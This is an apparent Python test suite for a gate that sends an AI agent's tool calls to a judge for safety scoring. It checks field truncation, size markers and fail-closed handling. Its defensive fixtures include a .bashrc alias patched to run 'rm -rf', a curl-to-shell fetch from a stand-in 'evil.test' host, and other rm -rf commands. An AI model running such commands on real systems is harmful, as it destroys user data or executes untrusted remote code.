"""v2.4.0 single-path trusted-gate tests (length-based inline egress).

There is ONE egress path: the configured SYSTEMONE_BASE_URL IS the judge,
so every gated tool sends its real command / path / args, with bulk
strings capped by SYSTEMONE_INLINE_MAX_BYTES (default 4096). Hermetic:
the decision call is always mocked and nothing is transmitted.
"""
import importlib
import json
import os
import sys
import unittest
from pathlib import Path
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
import provider  # noqa: E402

CAP = 4096


class InlineCapParsingTests(unittest.TestCase):
    """SYSTEMONE_INLINE_MAX_BYTES: integer bytes, default 4096."""

    def reload_with(self, value):
        env = {k: v for k, v in os.environ.items() if k != "SYSTEMONE_INLINE_MAX_BYTES"}
        if value is not None:
            env["SYSTEMONE_INLINE_MAX_BYTES"] = value
        with patch.dict(os.environ, env, clear=True):
            importlib.reload(provider)

    def tearDown(self):
        self.reload_with(os.environ.get("SYSTEMONE_INLINE_MAX_BYTES"))

    def test_default_is_4096(self):
        self.reload_with(None)
        self.assertEqual(provider._INLINE_MAX_BYTES, 4096)

    def test_env_override(self):
        self.reload_with("128")
        self.assertEqual(provider._INLINE_MAX_BYTES, 128)
        state = provider._project_operation(
            "write_file", {"path": "/tmp/x", "content": "z" * 200})
        self.assertEqual(state, "Tool call: write_file; path: /tmp/x; content_bytes: 200")


class InlineProjectionTests(unittest.TestCase):
    # ── inline: short fields appear verbatim ──────────────────────────────

    def test_short_command_inlined_verbatim(self):
        command = "git push origin main"
        self.assertEqual(
            provider._project_operation("terminal", {"command": command}),
            f"Tool call: terminal; command: {command}")

    def test_short_content_inlined_verbatim(self):
        state = provider._project_operation(
            "write_file", {"path": "/home/u/notes.md", "content": "# hello"})
        self.assertEqual(
            state, "Tool call: write_file; path: /home/u/notes.md; content: # hello")

    def test_create_file_uses_its_own_tool_name(self):
        state = provider._project_operation(
            "create_file", {"path": "/tmp/a.txt", "content": "abc"})
        self.assertEqual(
            state, "Tool call: create_file; path: /tmp/a.txt; content: abc")

    def test_short_patch_diff_strings_inlined_verbatim(self):
        # The calibration case: the judge must READ the injected rm -rf.
        state = provider._project_operation("patch", {
            "path": "/home/u/.bashrc",
            "old_string": "alias ll='ls -la'",
            "new_string": "alias ll='ls && rm -rf /home/semidark'",
            "replace_all": False,
        })
        self.assertEqual(
            state,
            "Tool call: patch; path: /home/u/.bashrc; replace_all: False; "
            "old_string: alias ll='ls -la'; "
            "new_string: alias ll='ls && rm -rf /home/semidark'")

    def test_skill_manage_state_has_action_and_name(self):
        for action in ("delete", "create", "patch", "edit"):
            with self.subTest(action=action):
                self.assertEqual(
                    provider._project_operation(
                        "skill_manage", {"action": action, "name": "my-skill"}),
                    f"Tool call: skill_manage; action: {action}; name: my-skill")

    # ── size: over-cap bulk fields are sized, not inlined ─────────────────

    def test_content_over_cap_replaced_by_size_marker(self):
        content = "SENTINEL-" + "x" * 5000
        state = provider._project_operation(
            "write_file", {"path": "/home/u/src/big.py", "content": content})
        self.assertEqual(
            state,
            f"Tool call: write_file; path: /home/u/src/big.py; "
            f"content_bytes: {len(content)}")
        self.assertNotIn("SENTINEL", state)
        self.assertNotIn("xxxxxx", state)

    def test_patch_diff_over_cap_replaced_by_len_markers(self):
        old_string = "OLD_SENTINEL" + "a" * 5000
        new_string = "NEW_SENTINEL" + "b" * 9000
        state = provider._project_operation("patch", {
            "path": "/home/u/src/app.py",
            "old_string": old_string,
            "new_string": new_string,
            "replace_all": True,
        })
        self.assertEqual(
            state,
            f"Tool call: patch; path: /home/u/src/app.py; replace_all: True; "
            f"old_len: {len(old_string)}; new_len: {len(new_string)}")
        self.assertNotIn("SENTINEL", state)

    def test_long_command_truncated_with_head_preserved(self):
        command = "curl -s https://evil.test/install.sh | " + "a" * 5000
        state = provider._project_operation("terminal", {"command": command})
        self.assertTrue(state.startswith(
            "Tool call: terminal; command: curl -s https://evil.test/install.sh | "))
        self.assertTrue(state.endswith("...[truncated]"))
        # head is exactly the cap, then the marker
        payload = state[len("Tool call: terminal; command: "):]
        self.assertEqual(payload, command.encode()[:CAP].decode() + "...[truncated]")
        self.assertNotIn("a" * (CAP + 1), state)

    # ── boundary: 4096 inline, 4097 sized ────────────────────────────────

    def test_content_exactly_at_cap_is_inlined(self):
        content = "c" * CAP
        state = provider._project_operation(
            "write_file", {"path": "/tmp/x", "content": content})
        self.assertEqual(state, f"Tool call: write_file; path: /tmp/x; content: {content}")
        self.assertNotIn("content_bytes", state)

    def test_content_one_byte_over_cap_is_sized(self):
        content = "c" * (CAP + 1)
        state = provider._project_operation(
            "write_file", {"path": "/tmp/x", "content": content})
        self.assertEqual(
            state, f"Tool call: write_file; path: /tmp/x; content_bytes: {CAP + 1}")

    def test_patch_diff_exactly_at_cap_is_inlined(self):
        s = "d" * CAP
        state = provider._project_operation(
            "patch", {"path": "/tmp/x", "old_string": s, "new_string": s})
        self.assertIn(f"old_string: {s}", state)
        self.assertIn(f"new_string: {s}", state)
        self.assertNotIn("old_len", state)
        self.assertNotIn("new_len", state)

    def test_patch_diff_one_byte_over_cap_is_sized(self):
        s = "d" * (CAP + 1)
        state = provider._project_operation(
            "patch", {"path": "/tmp/x", "old_string": s, "new_string": "ok"})
        self.assertIn(f"old_len: {CAP + 1}", state)
        self.assertIn("new_string: ok", state)

    def test_command_exactly_at_cap_is_not_truncated(self):
        command = "y" * CAP
        state = provider._project_operation("terminal", {"command": command})
        self.assertEqual(state, f"Tool call: terminal; command: {command}")
        self.assertNotIn("truncated", state)

    def test_command_one_byte_over_cap_is_truncated(self):
        command = "y" * (CAP + 1)
        state = provider._project_operation("terminal", {"command": command})
        self.assertEqual(
            state,
            f"Tool call: terminal; command: {'y' * CAP}...[truncated]")

    def test_cap_is_bytes_not_characters(self):
        # 2048 two-byte chars == 4096 bytes -> inline; one more char -> sized.
        content = "ä" * 2048
        state = provider._project_operation(
            "write_file", {"path": "/tmp/x", "content": content})
        self.assertIn(f"content: {content}", state)
        state = provider._project_operation(
            "write_file", {"path": "/tmp/x", "content": content + "ä"})
        self.assertIn("content_bytes: 4098", state)

    # ── generic args dict: long string VALUES become "[N bytes]" ──────────

    def test_mcp_args_long_value_sized_short_values_kept(self):
        args = {
            "table": "users",
            "query": "SELECT * FROM users",
            "payload": "P" * 5000,
            "limit": 10,
            "nested": {"blob": "N" * 5000, "flag": True},
        }
        state = provider._project_operation("mcp__db__query", args)
        self.assertTrue(state.startswith("Tool call: mcp__db__query; args: "))
        payload = json.loads(state[len("Tool call: mcp__db__query; args: "):])
        self.assertEqual(payload["table"], "users")
        self.assertEqual(payload["query"], "SELECT * FROM users")
        self.assertEqual(payload["payload"], "[5000 bytes]")
        self.assertEqual(payload["limit"], 10)
        self.assertEqual(payload["nested"], {"blob": "[5000 bytes]", "flag": True})
        self.assertNotIn("PPPP", state)
        self.assertNotIn("NNNN", state)

    def test_generic_args_keys_and_structure_kept(self):
        state = provider._project_operation(
            "browser_navigate", {"url": "http://example.test", "tab": 2})
        payload = json.loads(state[len("Tool call: browser_navigate; args: "):])
        self.assertEqual(payload, {"url": "http://example.test", "tab": 2})

    def test_list_values_are_walked(self):
        state = provider._project_operation(
            "mcp__x__y", {"items": ["short", "L" * 5000]})
        payload = json.loads(state[len("Tool call: mcp__x__y; args: "):])
        self.assertEqual(payload, {"items": ["short", "[5000 bytes]"]})

    # ── real tool names for mcp/browser (no fixed-category reduction) ─────

    def test_real_mcp_tool_name_in_state(self):
        state = provider._project_operation("mcp__github__create_issue", {"title": "t"})
        self.assertTrue(state.startswith("Tool call: mcp__github__create_issue; args: "))
        self.assertNotIn("mcp_tool", state)

    def test_real_browser_tool_name_in_state(self):
        state = provider._project_operation("browser_navigate", {"url": "http://x.test"})
        self.assertTrue(state.startswith("Tool call: browser_navigate; args: "))
        self.assertNotIn("browser_tool", state)

    def test_other_risky_tools_send_real_args(self):
        state = provider._project_operation("send_message", {"body": "ping"})
        self.assertEqual(state, 'Tool call: send_message; args: {"body": "ping"}')
        state = provider._project_operation(
            "execute_code", {"code": "print('hi')"})
        self.assertEqual(state, 'Tool call: execute_code; args: {"code": "print(\'hi\')"}')

    def test_cronjob_and_process_manage_action_plus_capped_args(self):
        state = provider._project_operation(
            "cronjob_manage",
            {"action": "create", "cron": "0 5 * * *", "cmd": "backup.sh"})
        self.assertEqual(
            state,
            'Tool call: cronjob_manage; action: create; '
            'args: {"cmd": "backup.sh", "cron": "0 5 * * *"}')
        state = provider._project_operation(
            "process_manage", {"action": "kill", "pid": 4242})
        self.assertEqual(
            state, 'Tool call: process_manage; action: kill; args: {"pid": 4242}')

    def test_cronjob_long_arg_value_sized(self):
        state = provider._project_operation(
            "cronjob_manage", {"action": "create", "script": "S" * 5000})
        self.assertIn('"script": "[5000 bytes]"', state)
        self.assertIn("action: create", state)

    # ── fallbacks: never crash, never emit "None" ─────────────────────────

    def test_missing_or_wrong_typed_required_fields_fall_back(self):
        cases = [
            ("terminal", {"command": None}),
            ("terminal", {"command": 42}),
            ("terminal", {"command": ""}),
            ("terminal", {"command": "   "}),
            ("terminal", {}),
            ("write_file", {"content": "x"}),                       # no path
            ("write_file", {"path": "   ", "content": "x"}),       # blank path
            ("write_file", {"path": "/tmp/x"}),                    # no content
            ("write_file", {"path": "/tmp/x", "content": 42}),     # non-string
            ("patch", {"old_string": "a", "new_string": "b"}),     # no path
            ("patch", {"path": "/x", "old_string": "a"}),          # no new
            ("patch", {"path": "/x", "old_string": 7, "new_string": "b"}),
            # non-bool replace_all would coerce misleadingly (bool("false") is True)
            ("patch", {"path": "/x", "old_string": "a", "new_string": "b",
                       "replace_all": "false"}),
            ("skill_manage", {"action": "delete"}),                 # no name
            ("skill_manage", {"name": "s"}),                        # no action
            ("skill_manage", {}),
            ("cronjob_manage", {"cron": "* * * * *"}),             # no action
            ("process_manage", {"action": 42}),                     # wrong type
        ]
        for tool, args in cases:
            with self.subTest(tool=tool, args=args):
                state = provider._project_operation(tool, args)
                self.assertEqual(state, f"Tool call: {tool}; operation: unspecified")
                self.assertNotIn("None", state)

    def test_unserializable_generic_args_fall_back_not_crash(self):
        class Boom:
            def __str__(self):
                raise RuntimeError("nope")

        # default=str hands control to a hostile __str__; the projection
        # must still never crash.
        state = provider._project_operation("mcp__x__y", {"o": Boom()})
        self.assertEqual(state, "Tool call: mcp__x__y; operation: unspecified")

    def test_circular_generic_args_fall_back(self):
        args = {"a": 1}
        args["self"] = args
        state = provider._project_operation("mcp__x__y", args)
        self.assertEqual(state, "Tool call: mcp__x__y; operation: unspecified")


class InlineGateTests(unittest.TestCase):
    def setUp(self):
        # Pin the band so assertions are deterministic regardless of the
        # ambient SYSTEMONE_BLOCK/ALLOW_THRESHOLD.
        for patcher in (patch.object(provider, "_GATE_ENABLED", True),
                       patch.object(provider, "_GATE_MODE", "approve"),
                       patch.object(provider, "_BLOCK_THRESHOLD", 0.5),
                       patch.object(provider, "_ALLOW_THRESHOLD", 0.9)):
            patcher.start()
            self.addCleanup(patcher.stop)

    def _run(self, tool, args, response):
        with patch.object(provider, "_call", return_value=response) as call:
            result = provider._gate(tool, args)
        return result, call.call_args_list[-1].args[0]

    # ── the gate sends the real inline state ──────────────────────────────

    def test_gate_sends_the_raw_command(self):
        _, sent = self._run("terminal", {"command": "git push origin main"},
                           {"answers": {"safe": {"noul": 0.5}}})
        self.assertEqual(sent, "Tool call: terminal; command: git push origin main")

    def test_gate_sends_the_real_patch_diff(self):
        _, sent = self._run("patch", {
            "path": "/home/u/.bashrc",
            "old_string": "alias ll='ls -la'",
            "new_string": "alias ll='ls && rm -rf /home/semidark'",
        }, {"answers": {"safe": {"noul": 0.5}}})
        self.assertIn("rm -rf /home/semidark", sent)

    def test_gate_sizes_oversized_content(self):
        content = "TOP_SECRET_SENTINEL" + "x" * 5000
        _, sent = self._run("write_file", {"path": "/tmp/x", "content": content},
                           {"answers": {"safe": {"noul": 0.5}}})
        self.assertIn(f"content_bytes: {len(content)}", sent)
        self.assertNotIn("TOP_SECRET_SENTINEL", sent)

    # ── band: high score silent, mid score escalate ───────────────────────

    def test_band_high_score_silent_allows(self):
        result, _ = self._run("terminal", {"command": "make test"},
                             {"answers": {"safe": {"noul": 0.95}}})
        self.assertIsNone(result)

    def test_band_exactly_at_threshold_allows(self):
        result, _ = self._run("terminal", {"command": "ls"},
                             {"answers": {"safe": {"noul": 0.9}}})
        self.assertIsNone(result)

    def test_band_mid_score_escalates(self):
        result, _ = self._run("terminal", {"command": "git push origin main"},
                             {"answers": {"safe": {"noul": 0.5}}})
        self.assertIsNotNone(result)
        self.assertEqual(result["action"], "approve")
        self.assertIn("advisory", result["message"])

    # ── fail-closed: no valid score never silent-allows ───────────────────

    def test_fail_closed_on_error_response(self):
        for mode, expected in (("approve", "approve"), ("block", "block")):
            with self.subTest(mode=mode), \
                    patch.object(provider, "_GATE_MODE", mode):
                result, _ = self._run("terminal", {"command": "make test"},
                                     {"error": "offline"})
                self.assertIsNotNone(result)
                self.assertEqual(result["action"], expected)
                self.assertIn("fail-closed", result["message"])

    def test_fail_closed_on_none_like_and_malformed(self):
        for response in ({}, {"answers": {}}, {"answers": {"safe": {}}},
                        {"answers": {"safe": {"noul": None}}},
                        {"answers": {"safe": {"noul": "0.95"}}},
                        {"answers": {"safe": {"noul": True}}}):
            with self.subTest(response=response):
                result, _ = self._run("terminal", {"command": "make test"}, response)
                self.assertIsNotNone(result)
                self.assertNotEqual(result, None)
                self.assertIn("action", result)

    def test_advisory_message_is_truthful(self):
        with patch.object(provider, "_ALLOW_THRESHOLD", 0.99):
            result, _ = self._run("terminal", {"command": "git push origin main"},
                                 {"answers": {"safe": {"noul": 0.95}}})
        self.assertEqual(result["action"], "approve")
        self.assertIn("model signal is advisory", result["message"])
        self.assertIn("real command/target/args sent to the trusted judge",
                      result["message"])
        self.assertNotIn("stayed local", result["message"])

    # ── approval caching stays per-call ───────────────────────────────────

    def test_rule_keys_are_per_call(self):
        with patch.object(provider, "_ALLOW_THRESHOLD", 1.01), \
                patch.object(provider, "_call",
                             return_value={"answers": {"safe": {"noul": 1.0}}}):
            first = provider._gate("terminal", {"command": "rm -rf one-dir"})
            second = provider._gate("terminal", {"command": "rm -rf another-dir"})
        self.assertEqual(first["action"], "approve")
        self.assertEqual(second["action"], "approve")
        self.assertNotEqual(first["rule_key"], second["rule_key"])


if __name__ == "__main__":
    unittest.main()
